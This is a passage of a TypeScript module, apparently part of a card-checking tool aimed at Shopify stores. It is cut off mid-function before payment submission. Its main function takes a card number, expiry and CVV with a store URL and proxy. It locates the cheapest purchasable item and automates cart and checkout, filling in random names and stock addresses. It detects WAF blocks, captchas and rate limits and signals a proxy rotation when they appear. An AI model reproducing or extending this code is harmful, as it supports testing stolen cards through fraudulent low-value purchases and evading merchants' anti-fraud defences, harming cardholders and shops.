import {
  buildDocumentHeaders,
  buildGqlHeaders,
  buildProbeHeaders,
  buildXhrHeaders,
  createShopifySession,
  type HttpResponse,
  type ShopifySession,
} from "@/integrations/shopify/http";
import {
  extractRealErrorFromText,
  gql as gqlCall,
  isCaptchaRequired,
  isWafBlock,
  looksLikeBlockOrThrottle,
  looksLikeConnectionError,
  RAW_POLL,
  RAW_SUBMIT,
} from "@/integrations/shopify/gql";
import {
  addressForCountry,
  buildBuyerAddress,
  currencyForCountry,
  genAttemptToken,
  genPageId,
  paymentReferer,
  pickAddress,
  randomName,
  type CompactAddress,
} from "@/integrations/shopify/address";
import {
  asArray,
  asRecord,
  asString,
  extractBetween,
  extractBuildId,
  extractBuyerIdentity,
  extractCheckoutSourceId,
  extractIdentificationSignature,
  extractMerchandiseId,
  extractPaymentSessionScope,
  extractPciBuild,
  extractQueueToken,
  extractScriptSignature,
  extractSessionIdentifier,
  extractSessionToken,
  extractSourceToken,
  extractSourceType,
  extractStableId,
  extractTransformerFingerprint,
  unescapeHtml,
} from "@/integrations/shopify/extract";

type Json = Record<string, unknown>;

export type ShopifyCardInput = {
  readonly number: string;
  readonly month: number;
  readonly year: number;
  readonly cvv: string;
};

export type ShopifyFlowOutcome = {
  readonly success: boolean;
  readonly message: string;
  readonly gateway: string;
  readonly price: string;
  readonly currency: string;
};

export type Candidate = {
  readonly variantId: string;
  readonly price: string;
  readonly handle: string;
  readonly requiresShipping: boolean;
};

const MIN_PRICE = 0.25;
const MIN_VARIANT_PRICE = 0.25;
const MAX_PRODUCT_PAGES = 20;
const RECEIPT_POLL_MAX = 5;
const P2_TOTAL_POLL_MAX = 3;

function negotiateResult(payload: Json): Json {
  const session = asRecord(asRecord(payload.data).session);
  const negotiate = asRecord(session.negotiate);
  return asRecord(negotiate.result);
}

const localeCountry: Readonly<Record<string, string>> = {
  ca: "CA", us: "US", gb: "DE", de: "DE",
  au: "AU", nz: "NZ", sg: "SG", ie: "IE",
  fr: "FR", es: "ES", it: "IT", nl: "NL",
  ch: "CH", jp: "JP", kr: "KR", hk: "HK",
  mx: "MX", br: "BR", in: "IN", th: "TH", cn: "CN",
};

const countryCurrency: Readonly<Record<string, string>> = {
  US: "USD", CA: "CAD", DE: "EUR", IE: "EUR", FR: "EUR", ES: "EUR",
  IT: "EUR", NL: "EUR", CH: "CHF", GB: "GBP", AU: "AUD", NZ: "NZD",
  SG: "SGD", JP: "JPY", KR: "KRW", HK: "HKD", MX: "MXN", BR: "BRL",
  IN: "INR", TH: "THB", CN: "CNY",
};

function positiveAmount(value: unknown): string | null {
  if (value === null || value === undefined) return null;
  const num = Number(value);
  if (!Number.isFinite(num) || num <= 0) return null;
  return String(value);
}

function ccDigits(cc: string): string {
  return cc.replace(/\D/g, "");
}

function ccBin(cc: string): string | null {
  const digits = ccDigits(cc);
  return digits.length >= 8 ? digits.slice(0, 8) : null;
}

function money(amount: string, currency: string): Json {
  return { value: { amount: String(amount), currencyCode: currency } };
}

function normalizeSiteUrl(rawUrl: string): {
  origin: string;
  variantHint: string | null;
  productHandle: string | null;
} {
  if (!rawUrl) return { origin: "", variantHint: null, productHandle: null };
  let url = rawUrl.trim();
  if (url.startsWith("ttps://")) url = `https://${url.slice(7)}`;
  else if (url.startsWith("https:/") && !url.startsWith("https://")) url = `https://${url.slice(8)}`;
  if (!url.startsWith("http://") && !url.startsWith("https://")) url = `https://${url}`;
  let parsed: URL;
  try {
    parsed = new URL(url);
  } catch {
    return { origin: "", variantHint: null, productHandle: null };
  }
  const origin = `${parsed.protocol}//${parsed.host}`;
  let variantHint: string | null = null;
  for (const key of ["id", "variant", "variant_id"]) {
    const value = parsed.searchParams.get(key);
    if (value && /^\d+$/.test(value.trim())) {
      variantHint = value.trim();
      break;
    }
  }
  const handleMatch = /\/products\/([^/?#]+)/.exec(parsed.pathname);
  return { origin, variantHint, productHandle: handleMatch?.[1] ?? null };
}

async function fetchPrimaryDomain(
  session: ShopifySession,
  origin: string,
  headers: Record<string, string>,
): Promise<string | null> {
  try {
    const response = await session.request(`${origin}/api/2024-01/graphql.json`, {
      method: "POST",
      headers,
      body: JSON.stringify({ query: "{ shop { primaryDomain { url } } }" }),
    });
    if (response.status === 200) {
      const payload = (await response.json()) as unknown;
      const shop = asRecord(asRecord(payload).data).shop;
      const primary = asRecord(asRecord(shop).primaryDomain);
      const resolved = asString(primary.url);
      if (resolved) return resolved.replace(/\/+$/, "");
    }
  } catch {
    // ignore
  }
  return null;
}

async function fetchStoreMeta(
  session: ShopifySession,
  domain: string,
): Promise<{ country: string; shipsTo: string[]; currency: string }> {
  const headers = {
    "user-agent":
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36",
    accept: "application/json,text/plain,*/*",
  };
  const domains: string[] = [domain];
  try {
    const host = new URL(domain).hostname;
    if (host && !host.includes(".myshopify.com")) {
      domains.push(`https://${host.split(".")[0]}.myshopify.com`);
    }
  } catch {
    // ignore
  }
  let country = "";
  let shipsTo: string[] = [];
  let currency = "";
  for (let attempt = 0; attempt < 2 && !(country && currency); attempt += 1) {
    for (const dom of domains) {
      if (country && currency) break;
      try {
        const response = await session.request(`${dom}/meta.json`, { method: "GET", headers });
        if (response.status === 200) {
          const record = asRecord((await response.json()) as unknown);
          if (!country) {
            const cc = asString(record.country).toUpperCase();
            if (cc.length === 2) {
              country = cc;
              shipsTo = asArray(record.ships_to_countries).map((item) => asString(item));
            }
          }
          if (!currency) {
            const cur = asString(record.currency).toUpperCase();
            if (cur) currency = cur;
          }
        }
      } catch {
        continue;
      }
    }
    if (country && currency) break;
    if (!country && !currency) await Bun.sleep(200);
    else break;
  }
  if (!currency) {
    try {
      const response = await session.request(`${domain}/cart.js`, {
        method: "GET",
        headers,
      });
      if (response.status === 200) {
        const cur = asString(asRecord((await response.json()) as unknown).currency).toUpperCase();
        if (cur) currency = cur;
      }
    } catch {
      // ignore
    }
  }
  return { country, shipsTo, currency: currency || "USD" };
}

export async function fetchCheapestViaSortkey(
  session: ShopifySession,
  domain: string,
  excludeVids?: Set<string>,
): Promise<Candidate | null> {
  if (!domain.startsWith("http")) domain = `https://${domain}`;
  const query = `query CheapestProducts($first: Int!) {
    products(first: $first, sortKey: PRICE, reverse: false) {
      edges { node { handle title variants(first: 100) { edges { node {
        id priceV2 { amount currencyCode } availableForSale requiresShipping
      }}}}}}}`;
  const headers = {
    "content-type": "application/json",
    accept: "application/json",
    "user-agent":
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    origin: domain,
    referer: `${domain}/`,
  };
  try {
    await Bun.sleep(120 + Math.random() * 200);
    const response = await session.request(`${domain}/api/2024-01/graphql.json`, {
      method: "POST",
      headers,
      body: JSON.stringify({ query, variables: { first: 100 } }),
    });
    if (response.status !== 200) return null;
    const payload = (await response.json()) as unknown;
    const root = asRecord(payload);
    if (root.errors) return null;
    const edges = asArray(asRecord(asRecord(root.data).products).edges);
    const addonKeywords = ["donation"];
    let cheapest: Candidate | null = null;
    let cheapestPrice = Number.POSITIVE_INFINITY;
    for (const edge of edges) {
      const node = asRecord(asRecord(edge).node);
      const handle = asString(node.handle);
      const title = asString(node.title).toLowerCase();
      if (addonKeywords.some((keyword) => title.includes(keyword))) continue;
      for (const variantEdge of asArray(asRecord(node.variants).edges)) {
        const vn = asRecord(asRecord(variantEdge).node);
        if (vn.availableForSale === false) continue;
        const vid = asString(vn.id).split("/").at(-1) ?? "";
        const price = Number(asString(asRecord(vn.priceV2).amount));
        if (!Number.isFinite(price)) continue;
        const requiresShipping =
          typeof vn.requiresShipping === "boolean" ? vn.requiresShipping : true;
        if (price < MIN_VARIANT_PRICE) continue;
        if (excludeVids && excludeVids.has(vid)) continue;
        if (price < cheapestPrice) {
          cheapestPrice = price;
          cheapest = { variantId: vid, price: price.toFixed(2), handle, requiresShipping };
        }
      }
    }
    return cheapest;
  } catch {
    return null;
  }
}

export async function fetchCheapestCandidate(
  session: ShopifySession,
  domain: string,
  excludeVids?: Set<string>,
): Promise<Candidate | null> {
  const endpoints = [`${domain}/products.json`, `${domain}/collections/all/products.json`];
  const headers = buildProbeHeaders();
  for (const baseUrl of endpoints) {
    let best: Candidate | null = null;
    let bestPrice = Number.POSITIVE_INFINITY;
    for (let page = 1; page <= MAX_PRODUCT_PAGES; page += 1) {
      let response: HttpResponse;
      try {
        response = await session.request(`${baseUrl}?limit=250&page=${page}`, {
          method: "GET",
          headers,
        });
      } catch {
        break;
      }
      if (response.status === 400 || response.status === 403 || response.status === 404) break;
      if (response.status !== 200) break;
      const payload = (await response.json()) as unknown;
      const items = asArray(asRecord(payload).products);
      if (items.length === 0) break;
      for (const prod of items) {
        const product = asRecord(prod);
        const handle = asString(product.handle);
        for (const variant of asArray(product.variants)) {
          const v = asRecord(variant);
          if (v.available === false) continue;
          const price = Number(asString(v.price));
          if (!Number.isFinite(price)) continue;
          if (price < MIN_PRICE || price >= bestPrice) continue;
          if (v.requires_shipping === false) continue;
          const vid = asString(v.id);
          if (excludeVids && excludeVids.has(vid)) continue;
          bestPrice = price;
          best = { variantId: vid, price: price.toFixed(2), handle, requiresShipping: true };
        }
      }
      if (best) return best;
    }
  }
  return null;
}

async function storefrontCartAdd(
  session: ShopifySession,
  domain: string,
  variantId: string,
  referer: string,
): Promise<
  | { ok: true; variantId: string; price: string; requiresShipping: boolean }
  | { ok: false; message: string }
> {
  const headers = {
    ...buildXhrHeaders(domain),
    "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
    accept: "application/json, text/javascript, */*; q=0.01",
    "x-requested-with": "XMLHttpRequest",
    referer: referer || `${domain}/`,
  };
  const body = `id=${encodeURIComponent(variantId)}&quantity=1&form_type=product&utf8=%E2%9C%93`;
  let response: HttpResponse | null = null;
  for (let attempt = 0; attempt < 3; attempt += 1) {
    try {
      response = await session.request(`${domain}/cart/add.js`, {
        method: "POST",
        headers,
        body,
      });
      break;
    } catch {
      if (attempt < 2) await Bun.sleep(300 + attempt * 200);
    }
  }
  if (!response) return { ok: false, message: "Change Proxy" };
  if (response.status === 422) {
    let msg = "unavailable";
    try {
      const payload = (await response.json()) as unknown;
      const record = asRecord(payload);
      msg = asString(record.description) || asString(record.message) || "unavailable";
    } catch {
      msg = "unavailable";
    }
    const lower = msg.toLowerCase();
    if (lower.includes("not valid") || lower.includes("invalid") || lower.includes("unavailable")) {
      return { ok: false, message: "Change Proxy" };
    }
    return { ok: false, message: `Cart: ${msg.slice(0, 80)}` };
  }
  if (response.status !== 200) {
    const text = await response.text();
    if (
      looksLikeBlockOrThrottle(text) ||
      [423, 429, 430, 500, 502, 503, 520, 521, 522, 523, 524].includes(response.status)
    ) {
      return { ok: false, message: "Change Proxy" };
    }
    return { ok: false, message: `Cart failed: ${response.status}` };
  }
  let payload: unknown;
  try {
    payload = await response.json();
  } catch {
    return { ok: false, message: "Cart failed: bad JSON" };
  }
  const record = asRecord(payload);
  let item: Json | undefined;
  if (Array.isArray(record.items) && record.items.length > 0) {
    const items = record.items.map(asRecord);
    item = items.find((entry) => String(entry.variant_id) === variantId) ?? items[0];
  } else if (record.variant_id || record.id) {
    item = record;
  }
  if (!item) return { ok: false, message: "Cart failed: no items" };
  const rawPrice = item.final_price ?? item.price ?? 0;
  let priceStr = "0.00";
  const rawPriceNum = Number(rawPrice);
  if (Number.isFinite(rawPriceNum)) {
    const hasDecimal = typeof rawPrice === "string" && rawPrice.includes(".");
    priceStr = (hasDecimal ? rawPriceNum : rawPriceNum / 100).toFixed(2);
  }
  return {
    ok: true,
    variantId: String(item.variant_id ?? variantId),
    price: priceStr,
    requiresShipping: item.requires_shipping !== false,
  };
}

async function viewCartPage(
  session: ShopifySession,
  domain: string,
  referer: string,
): Promise<string> {
  const headers = buildDocumentHeaders({
    "sec-fetch-site": "same-origin",
    referer: referer || `${domain}/`,
  });
  try {
    const response = await session.request(`${domain}/cart`, { method: "GET", headers });
    if (response.status === 200) return response.text();
  } catch {
    // ignore
  }
  return "";
}

async function resolveCheckoutAfterCart(
  session: ShopifySession,
  domain: string,
  cartHtml: string,
  country: string,
): Promise<{ checkoutUrl: string; text: string; response: HttpResponse | null }> {
  try {
    const headers = buildDocumentHeaders({ "sec-fetch-site": "same-origin", referer: `${domain}/cart` });
    const upper = (country || "US").toUpperCase();
    const path = `${domain}/checkout${upper.length === 2 ? `?country=${upper}` : ""}`;
    const response = await session.request(path, { method: "GET", headers });
    if (response.url.includes("/checkouts/")) {
      return { checkoutUrl: response.url, text: await response.text(), response };
    }
    if (response.url.includes("authentication") || response.url.includes("oauth")) {
      return { checkoutUrl: "AUTH_REQUIRED", text: "", response };
    }
  } catch {
    // fall through
  }

  const postHeaders = {
    ...buildDocumentHeaders({ "sec-fetch-site": "same-origin", referer: `${domain}/cart` }),
    "content-type": "application/x-www-form-urlencoded",
  };
  const token = extractBetween(cartHtml, 'name="authenticity_token" value="', '"');
  const body = `checkout=&authenticity_token=${encodeURIComponent(token ?? "")}`;
  try {
    const response = await session.request(`${domain}/cart`, {
      method: "POST",
      headers: postHeaders,
      body,
    });
    const location = response.headers.get("location");
    if (location) {
      const full = location.startsWith("http") ? location : `${domain}${location}`;
      const redirHeaders = buildDocumentHeaders({
        "sec-fetch-site": "same-origin",
        referer: `${domain}/cart`,
      });
      const redirect = await session.request(full, { method: "GET", headers: redirHeaders });
      if (redirect.url.includes("/checkouts/")) {
        return { checkoutUrl: redirect.url, text: await redirect.text(), response: redirect };
      }
      if (redirect.url.includes("authentication") || redirect.url.includes("oauth")) {
        return { checkoutUrl: "AUTH_REQUIRED", text: "", response: redirect };
      }
    }
  } catch {
    // ignore
  }

  try {
    const headers = buildDocumentHeaders({ "sec-fetch-site": "same-origin", referer: `${domain}/cart` });
    const response = await session.request(`${domain}/checkout`, { method: "GET", headers });
    if (response.url.includes("/checkouts/")) {
      return { checkoutUrl: response.url, text: await response.text(), response };
    }
    if (response.url.includes("authentication") || response.url.includes("oauth")) {
      return { checkoutUrl: "AUTH_REQUIRED", text: "", response };
    }
  } catch {
    // ignore
  }

  for (const path of [`${domain}/cart?checkout=1`, `${domain}/checkout?checkout=1`]) {
    try {
      const headers = buildDocumentHeaders({ "sec-fetch-site": "same-origin", referer: `${domain}/cart` });
      const response = await session.request(path, { method: "GET", headers });
      if (response.url.includes("/checkouts/")) {
        return { checkoutUrl: response.url, text: await response.text(), response };
      }
      if (response.url.includes("authentication") || response.url.includes("oauth")) {
        return { checkoutUrl: "AUTH_REQUIRED", text: "", response };
      }
    } catch {
      continue;
    }
  }
  return { checkoutUrl: "", text: "", response: null };
}// ==== amount/payment extraction helpers ====

type ExtractedAmounts = {
  checkoutTotal: string | null;
  total: string | null;
  running: string | null;
  paymentIdentifier: string | null;
  paymentStableId: string | null;
  paymentDueAt: unknown;
  paymentSpecial: string | null;
  gateway: string | null;
  flexibilityTerms: unknown;
};

function extractAmountsFromSeller(sellerProposal: Json): ExtractedAmounts {
  const out: ExtractedAmounts = {
    checkoutTotal: null,
    total: null,
    running: null,
    paymentIdentifier: null,
    paymentStableId: null,
    paymentDueAt: null,
    paymentSpecial: null,
    gateway: null,
    flexibilityTerms: null,
  };
  const checkoutRaw = asRecord(asRecord(sellerProposal.checkoutTotal).value).amount;
  if (checkoutRaw !== null && checkoutRaw !== undefined) out.checkoutTotal = String(checkoutRaw);
  const totalRaw = asRecord(asRecord(sellerProposal.total).value).amount;
  if (totalRaw !== null && totalRaw !== undefined) out.total = String(totalRaw);
  const runningRaw = asRecord(asRecord(sellerProposal.runningTotal).value).amount;
  if (runningRaw !== null && runningRaw !== undefined) out.running = String(runningRaw);

  const payment = asRecord(sellerProposal.payment);
  if (asString(payment.__typename) === "FilledPaymentTerms") {
    const available = asArray(payment.availablePaymentLines).map(asRecord);
    let best: Json | null = null;
    for (const entry of available) {
      const pm = asRecord(entry.paymentMethod);
      const identifier = asString(pm.paymentMethodIdentifier);
      if (!identifier) continue;
      const flex = Boolean(
        pm.paymentFlexibilityPaymentTermsTemplate ||
          pm.paymentFlexibility ||
          pm.flexibility ||
          asString(pm.name).toLowerCase().includes("installment") ||
          asString(pm.name).toLowerCase().includes("klarna") ||
          asString(pm.name).toLowerCase().includes("afterpay"),
      );
      if (flex) continue;
      if (pm.checkoutHostedFields) {
        best = pm;
        break;
      }
      if (best === null) best = pm;
    }
    if (best) {
      out.paymentIdentifier = asString(best.paymentMethodIdentifier);
      out.gateway = asString(best.extensibilityDisplayName) || asString(best.name) || null;
    }
  }
  const paymentLines = asArray(payment.paymentLines);
  if (paymentLines.length > 0) {
    const first = asRecord(paymentLines[0]);
    const stableId = asString(first.stableId);
    if (stableId) out.paymentStableId = stableId;
    if (first.dueAt !== null && first.dueAt !== undefined) out.paymentDueAt = first.dueAt;
    const special = asString(first.specialInstructions);
    if (special) out.paymentSpecial = special;
  }
  const pft = payment.paymentFlexibilityPaymentTermsTemplate;
  if (pft && typeof pft === "object" && !Array.isArray(pft) && asString(asRecord(pft).id)) {
    out.flexibilityTerms = pft;
  }
  return out;
}

function extractMerchStableId(deliveryLine: Json): string {
  const tm = asRecord(deliveryLine.targetMerchandise);
  for (const key of ["linesV2", "lines"]) {
    const lines = tm[key];
    if (Array.isArray(lines) && lines.length > 0) {
      const sid = asString(asRecord(lines[0]).stableId);
      if (sid) return sid;
    }
  }
  const tml = asRecord(deliveryLine.targetMerchandiseLines);
  const lines = asRecord(tml).lines;
  if (Array.isArray(lines) && lines.length > 0) {
    const sid = asString(asRecord(lines[0]).stableId);
    if (sid) return sid;
  }
  return asString(deliveryLine.stableId);
}

function resolveDeliveryStrategy(deliveryLine: Json): string {
  const strategies = asArray(deliveryLine.availableDeliveryStrategies).map(asRecord);
  const candidates = strategies.filter((strategy) => asString(strategy.handle));
  if (candidates.length > 0) {
    const priced: Array<{ strategy: Json; price: number }> = [];
    for (const strategy of candidates) {
      const amount = asRecord(asRecord(strategy.amount).value).amount;
      if (amount !== null && amount !== undefined) {
        const value = Number(amount);
        if (Number.isFinite(value)) priced.push({ strategy, price: value });
      }
    }
    priced.sort((left, right) => left.price - right.price);
    if (priced.length > 0) return asString(priced[0]?.strategy.handle);
    return asString(candidates[0]?.handle);
  }
  const selected = asRecord(deliveryLine.selectedDeliveryStrategy);
  return asString(selected.handle);
}

function extractRequiresShippingFromLine(deliveryLine: Json): boolean | undefined {
  const tm = asRecord(deliveryLine.targetMerchandise);
  const lines = Array.isArray(tm.linesV2)
    ? tm.linesV2
    : Array.isArray(tm.lines)
      ? tm.lines
      : [];
  if (lines.length > 0) {
    const merch = asRecord(asRecord(lines[0]).merchandise);
    if ("requiresShipping" in merch) return Boolean(merch.requiresShipping);
  }
  return undefined;
}

function hasActiveCaptcha(sellerProposal: Json): boolean {
  const cap = asRecord(sellerProposal.captcha);
  const typeName = asString(cap.__typename);
  if (typeName === "Captcha") {
    const provider = cap.provider;
    return provider !== null && provider !== undefined && provider !== "PENDING";
  }
  return false;
}

function billingStreet(buyer: { street: string; address2: string; city: string; state: string; postcode: string; firstName: string; lastName: string; phone: string }, country: string): Json {
  return {
    address1: buyer.street,
    address2: buyer.address2 || "",
    city: buyer.city,
    countryCode: country,
    postalCode: buyer.postcode,
    firstName: buyer.firstName,
    lastName: buyer.lastName,
    zoneCode: buyer.state,
    phone: buyer.phone || "",
  };
}

function paymentMethodWrapper(direct: Json): Json {
  return {
    directPaymentMethod: direct,
    giftCardPaymentMethod: null,
    ownedGiftCardPaymentMethod: null,
    redeemablePaymentMethod: null,
    walletPaymentMethod: null,
    walletsPlatformPaymentMethod: null,
    localPaymentMethod: null,
    paymentOnDeliveryMethod: null,
    paymentOnDeliveryMethod2: null,
    manualPaymentMethod: null,
    customPaymentMethod: null,
    offsitePaymentMethod: null,
    customOnsitePaymentMethod: null,
    deferredPaymentMethod: null,
    customerCreditCardPaymentMethod: null,
    paypalBillingAgreementPaymentMethod: null,
    remotePaymentInstrument: null,
  };
}

function targetMerchandiseLines(stableId: string): Json {
  return stableId ? { lines: [{ stableId }] } : { any: true };
}

function noneDeliveryLine(stableId: string): Json {
  return {
    selectedDeliveryStrategy: {
      deliveryStrategyMatchingConditions: {
        estimatedTimeInTransit: { any: true },
        shipments: { any: true },
      },
      options: {},
    },
    targetMerchandiseLines: targetMerchandiseLines(stableId),
    deliveryMethodTypes: ["NONE"],
    expectedTotalPrice: { any: true },
    destinationChanged: true,
  };
}

function initialShippingLine(street: Json, stableId: string): Json {
  return {
    destination: { partialStreetAddress: { ...street } },
    selectedDeliveryStrategy: {
      deliveryStrategyMatchingConditions: {
        estimatedTimeInTransit: { any: true },
        shipments: { any: true },
      },
      options: {},
    },
    targetMerchandiseLines: targetMerchandiseLines(stableId),
    deliveryMethodTypes: ["SHIPPING"],
    expectedTotalPrice: { any: true },
    destinationChanged: true,
  };
}

function shippingDeliveryLine(stableId: string, strategyHandle: string, street: Json): Json {
  const line: Json = {
    destination: { streetAddress: { ...street } },
    targetMerchandiseLines: targetMerchandiseLines(stableId),
    deliveryMethodTypes: ["SHIPPING"],
    expectedTotalPrice: { any: true },
    destinationChanged: true,
  };
  if (strategyHandle) {
    line.selectedDeliveryStrategy = {
      deliveryStrategyByHandle: { handle: strategyHandle, customDeliveryRate: false },
      options: {},
    };
  } else {
    line.selectedDeliveryStrategy = {
      deliveryStrategyMatchingConditions: {
        estimatedTimeInTransit: { any: true },
        shipments: { any: true },
      },
      options: {},
    };
  }
  return line;
}

export async function processShopifyCard(
  card: ShopifyCardInput,
  siteUrl: string,
  variantId: string | null,
  proxyUrl: string | undefined,
): Promise<ShopifyFlowOutcome> {
  let gatewayFinal = "UNKNOWN";
  let currency = "USD";
  let priceFallback = "0.00";

  const { origin, variantHint, productHandle } = normalizeSiteUrl(siteUrl);
  if (!origin) {
    return { success: false, message: "Invalid site URL", gateway: gatewayFinal, price: priceFallback, currency };
  }
  if (!variantId && variantHint) variantId = variantHint;

  let ourl = origin;
  const session = createShopifySession(ourl, proxyUrl);

  try {
    // Warmup root
    let warmOk = false;
    for (let attempt = 0; attempt < 2; attempt += 1) {
      try {
        await session.request(`${ourl}/`, { method: "GET", headers: buildDocumentHeaders() });
        warmOk = true;
        break;
      } catch (error) {
        if (attempt < 1) await Bun.sleep(300);
        else void error;
      }
    }
    if (!warmOk) {
      return { success: false, message: "Change Proxy", gateway: gatewayFinal, price: priceFallback, currency };
    }

    const primaryPromise = fetchPrimaryDomain(session, ourl, buildXhrHeaders(ourl)).catch(
      () => null,
    );
    const [primary, storeMeta] = await Promise.all([
      primaryPromise,
      fetchStoreMeta(session, ourl),
    ]);
    if (primary && primary !== ourl.replace(/\/+$/, "")) ourl = primary;
    const storeCountry = storeMeta.country;
    currency = storeMeta.currency;

    const variant = variantId ?? null;
    let candidate: Candidate | null = null;
    if (!variant) {
      try {
        candidate = await fetchCheapestViaSortkey(session, ourl);
      } catch {
        candidate = null;
      }
      if (!candidate) {
        try {
          candidate = await fetchCheapestCandidate(session, ourl);
        } catch {
          candidate = null;
        }
      }
    }
    if (!candidate && !variant) {
      return { success: false, message: "<b>No Purchasable Products!</b>", gateway: gatewayFinal, price: "0.00", currency };
    }

    let numericVariant = variant ?? candidate?.variantId ?? "";
    if (!numericVariant) {
      return { success: false, message: "<b>No Purchasable Products!</b>", gateway: gatewayFinal, price: "0.00", currency };
    }
    if (!variant && candidate) priceFallback = candidate.price;
    const handle = candidate?.handle ?? productHandle ?? "";

    let addReferer = handle ? `${ourl}/products/${handle}` : `${ourl}/`;
    let cartAdd = await storefrontCartAdd(session, ourl, numericVariant, addReferer);
    if (!cartAdd.ok && cartAdd.message.startsWith("Cart:")) {
      const bad = new Set<string>([numericVariant]);
      for (let attempt = 0; attempt < 3; attempt += 1) {
        const alt =
          (await fetchCheapestViaSortkey(session, ourl, bad)) ??
          (await fetchCheapestCandidate(session, ourl, bad));
        if (!alt) break;
        numericVariant = alt.variantId;
        priceFallback = alt.price;
        const altHandle = alt.handle || handle;
        addReferer = altHandle ? `${ourl}/products/${altHandle}` : `${ourl}/`;
        cartAdd = await storefrontCartAdd(session, ourl, numericVariant, addReferer);
        if (cartAdd.ok) break;
        bad.add(numericVariant);
      }
    }
    if (!cartAdd.ok) {
      return { success: false, message: cartAdd.message, gateway: gatewayFinal, price: priceFallback, currency };
    }
    const variantIdFinal = cartAdd.variantId;
    priceFallback = cartAdd.price;
    const cartRequiresShipping = cartAdd.requiresShipping;

    const cartHtml = await viewCartPage(session, ourl, addReferer);
    const ckCountry = storeCountry || "US";
    let checkout = await resolveCheckoutAfterCart(session, ourl, cartHtml, ckCountry);
    let crtry = 0;
    while ((!checkout.checkoutUrl || !checkout.text || isWafBlock(checkout.text)) && crtry < 2) {
      crtry += 1;
      await Bun.sleep(600 + crtry * 500);
      checkout = await resolveCheckoutAfterCart(session, ourl, cartHtml, ckCountry);
    }
    if (checkout.checkoutUrl === "AUTH_REQUIRED") {
      return { success: false, message: "Site requires login!", gateway: gatewayFinal, price: priceFallback, currency };
    }
    if (!checkout.checkoutUrl || !checkout.response) {
      if (isWafBlock(checkout.text)) {
        return { success: false, message: "Change Proxy", gateway: gatewayFinal, price: priceFallback, currency };
      }
      return { success: false, message: "Failed to get checkout URL", gateway: gatewayFinal, price: priceFallback, currency };
    }

    const checkoutUrl = checkout.checkoutUrl;
    const checkoutText = checkout.text;
    const checkoutOrigin = new URL(checkoutUrl).host;
    await Bun.sleep(250);

    const sourceId =
      extractCheckoutSourceId(checkoutUrl) ||
      crypto.randomUUID().replace(/-/g, "").toUpperCase();
    const attemptToken = genAttemptToken(sourceId);
    const pageId = genPageId();
    const gqlReferer = paymentReferer(checkoutUrl);

    let sst = extractSessionToken(checkoutText, checkout.response.headers);
    if (!sst) {
      for (const [start, end] of [
        ["name=serialized-sessionToken content='\"", "\"'"],
        ['name="serialized-sessionToken" content=\'"', '"\'' ],
        ['name="serialized-sessionToken" content="&quot;', "&quot;"],
        ['name="serialized-sessionToken" content="', '"'],
        ['"serializedSessionToken":"', '"'],
        ['data-session-token="', '"'],
        ['"sessionToken":"', '"'],
      ] as const) {
        const found = extractBetween(checkoutText, start, end);
        if (found) {
          sst = found.replace(/&quot;/g, "").trim().replace(/^["']|["']$/g, "");
          break;
        }
      }
    }
    if (checkoutUrl.toLowerCase().includes("login")) {
      return { success: false, message: "Site requires login!", gateway: gatewayFinal, price: priceFallback, currency };
    }
    if (!sst) {
      const lower = checkoutText.toLowerCase();
      if (looksLikeBlockOrThrottle(checkoutText)) {
        let why = "throttle/WAF";
        if (lower.includes("too many") || lower.includes("rate")) why = "rate-limit";
        else if (lower.includes("captcha")) why = "captcha";
        return { success: false, message: `Change Proxy (no token: ${why})`, gateway: gatewayFinal, price: priceFallback, currency };
      }
      return { success: false, message: `Failed to get session token (len=${checkoutText.length})`, gateway: gatewayFinal, price: priceFallback, currency };
    }

    const unescaped = unescapeHtml(checkoutText);
    const queueToken = extractQueueToken(checkoutText);
    const stableId = extractStableId(checkoutText) || crypto.randomUUID();
    const merch = extractMerchandiseId(checkoutText, variantIdFinal);

    let htmlCurrency = "";
    const presentment = /"presentmentCurrency"\s*:\s*"([A-Z]{3})"/.exec(unescaped);
    if (presentment?.[1]) {
      htmlCurrency = presentment[1];
      if (htmlCurrency !== currency) currency = htmlCurrency;
    } else {
      const cc = /"currencyCode"\s*:\s*"([A-Z]{3})"/.exec(unescaped);
      if (cc?.[1]) {
        htmlCurrency = cc[1];
        if (htmlCurrency !== currency) currency = htmlCurrency;
      }
    }

    const buyerIdentity = extractBuyerIdentity(checkoutText);
    const htmlCountry = buyerIdentity.countryCode;

    let addr: CompactAddress;
    let storeForced = false;
    if (storeCountry) {
      const candidateAddr = addressForCountry(storeCountry);
      if (candidateAddr) {
        if (!htmlCurrency) {
          const targetCcy = currencyForCountry(storeCountry) || currency;
          if (targetCcy && targetCcy !== currency) currency = targetCcy;
        }
        addr = candidateAddr;
        storeForced = true;
      } else {
        addr = pickAddress(currency);
      }
    } else {
      addr = pickAddress(currency);
    }

    let locale: string | null = null;
    const localeMatch = /\/en-([a-z]{2})(?:\/|\?|$)/.exec(checkoutUrl);
    if (localeMatch?.[1]) locale = localeMatch[1];
    if (!storeForced && locale && localeCountry[locale]) {
      const lc = localeCountry[locale] as string;
      const lcAddr = addressForCountry(lc);
      if (lcAddr) {
        addr = lcAddr;
        const targetCcy = countryCurrency[lc];
        if (!htmlCurrency && targetCcy && targetCcy !== currency) currency = targetCcy;
      }
    }
    if (!storeForced && htmlCountry && !(locale && localeCountry[locale])) {
      if ((currency || "").toUpperCase() === "USD") {
        addr = addressForCountry("US") as CompactAddress;
      } else if (addressForCountry(htmlCountry)) {
        addr = addressForCountry(htmlCountry) as CompactAddress;
      }
    }

    const countryCode = addr.countryCode;
    const [firstName, lastName] = randomName();
    const buyer = buildBuyerAddress(addr, firstName, lastName);
    const street = billingStreet(buyer, countryCode);

    const buildId = extractBuildId(checkoutText);
    const pciBuild = extractPciBuild(checkoutText);
    const transformerFp = extractTransformerFingerprint(checkoutText);
    const identSig = extractIdentificationSignature(checkoutText);
    const scriptSig = extractScriptSignature(checkoutText);
    void extractPaymentSessionScope(checkoutText);
    const sessionIdentifier = extractSessionIdentifier(checkoutText);
    const sourceToken = extractSourceToken(checkoutText);
    const sourceType = extractSourceType(checkoutText);
    void sourceToken;
    void sourceType;

    const gqlHeaders = buildGqlHeaders({
      origin: checkoutOrigin,
      sourceId,
      sessionToken: sst,
      referer: gqlReferer,
      buildId: buildId || null,
      identSig: identSig || null,
      sessionIdentifier: sessionIdentifier || null,
    });

    let negotiatedStableId = stableId;
